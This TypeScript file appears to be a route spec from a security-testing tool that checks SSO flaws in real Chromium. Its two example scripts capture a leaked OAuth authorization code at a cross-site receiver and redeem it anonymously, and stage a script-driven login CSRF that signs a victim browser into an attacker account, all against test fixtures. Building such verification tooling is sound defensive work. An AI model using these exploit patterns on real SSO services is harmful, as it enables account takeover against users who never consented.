/**
 * The `browser_sso` route spec (auto-discovered; `oracle-spec-registry.ts` compiles it at its `menuRank`):
 * Mode 2 real-Chromium SSO verification (`3A` `sso_credential_leak` and `3B` `sso_login_csrf`). It settles through
 * the terminal arm's per-oracle handler (`prove-cross-site-settlement.ts` -> `evaluateBrowserSso`), never a new
 * settlement arm.
 */
import type { RouteRow } from '../oracle-spec-row-helpers.ts'
import type { RouteCanSettle } from '../oracle-module-contract.ts'
import { crossSiteClaimOf } from '../prove-sealed-round-facts.ts'

export const spec: RouteRow = {
  isolation: { kind: 'plant_scoped' },
  nonAuthz: false,
  effectPlane: 'cross_site_boundary',
  proofFamily: 'cross_site',
  anonControlPolicy: 'none',
  preProbeIntent: 'none',
  menuRank: 257,
  personas: 'any',
  route: ['browser_sso', 'terminal', 'sso_credential_leak'],
  aliases: ['sso_credential_leak', 'sso_login_csrf'],
  summary:
    'An SSO authorization artifact leaks to a cross-site receiver and redeems anonymously (`sso_credential_leak`), or a cross-site callback logs the victim browser into the attacker account (`sso_login_csrf`).',
  note:
    'Use `kovo.crossSite(routes?)` with real Chromium pages and host-minted victimCanary markers. For ' +
    'sso_credential_leak (3A), run the anonymous baseline read before the victim callback, capture the leaked ' +
    'artifact on xs or via trusted postMessage, then redeem anonymously without client secrets. For ' +
    'sso_login_csrf (3B), mint the attacker callback in the attacker context, deliver it cross-site to a fresh ' +
    'unauthenticated victim context bracketed by identical readbacks, and replay a tampered callback in a third ' +
    'isolated context.',
  modes: [
    {
      spec: 'sso_credential_leak read | +witness |',
      ex: `const { owner, anon } = kovo.users
if (!owner) throw new Error('needs an authenticated user')
const canary = kovo.mint('victimCanary')
await owner.fetch('/fixture-a/profile/note', { method: 'POST', json: { note: canary } })
const xs = await kovo.crossSite()
const redirectUri = \`\${xs.origin}/cb\`
await anon.fetch('/fixture-a/oauth/token', {
  method: 'POST',
  form: { grant_type: 'authorization_code', redirect_uri: redirectUri },
})
const page = await xs.newPage(owner)
await page.goto(
  \`\${kovo.origin}/fixture-a/oauth/authorize?client_id=app&redirect_uri=\${encodeURIComponent(redirectUri)}\`,
)
const cb = await xs.waitForRequest('/cb')
await page.close()
await anon.fetch('/fixture-a/oauth/token', {
  method: 'POST',
  form: { grant_type: 'authorization_code', redirect_uri: redirectUri, code: cb.query.code ?? '' },
})`,
    },
    {
      spec: 'sso_login_csrf write | +witness |',
      ex: `const { owner, outsider, anon } = kovo.users
const attacker = outsider ?? owner
if (!attacker) throw new Error('needs an authenticated user')
const canary = kovo.mint('victimCanary')
await attacker.fetch('/fixture-a/profile/note', { method: 'POST', json: { note: canary } })
const start = await attacker.fetch('/fixture-a/sso/start')
const rawLoc = start.headers.get('location')
if (!rawLoc) throw new Error('expected SSO callback redirect')
const callbackUrl = new URL(rawLoc, kovo.origin).href
const tamperedUrl = callbackUrl.replace(/code=[^&]+/, 'code=tampered-invalid-code')
const xs = await kovo.crossSite({
  '/login-victim': \`<script>location.assign(\${JSON.stringify(callbackUrl)})</script>\`,
  '/login-control': \`<script>location.assign(\${JSON.stringify(tamperedUrl)})</script>\`,
})
const victim = await xs.newPage(anon)
await victim.goto(\`\${kovo.origin}/fixture-a/account\`)
await victim.goto(\`\${xs.origin}/login-victim\`)
await victim.waitForURL(u => u.origin === kovo.origin)
await victim.goto(\`\${kovo.origin}/fixture-a/account\`)
await victim.close()
const control = await xs.newPage(anon)
await control.goto(\`\${xs.origin}/login-control\`)
await control.waitForURL(u => u.origin === kovo.origin)
await control.goto(\`\${kovo.origin}/fixture-a/account\`)
await control.close()`,
    },
  ],
}

/** Universal `kovo-run --prove` candidate: cross-site pages driven outside the `kovo.control` / `kovo.probe` blocks. */
export const canSettle: RouteCanSettle = f => crossSiteClaimOf(f) === 'sso_callback'
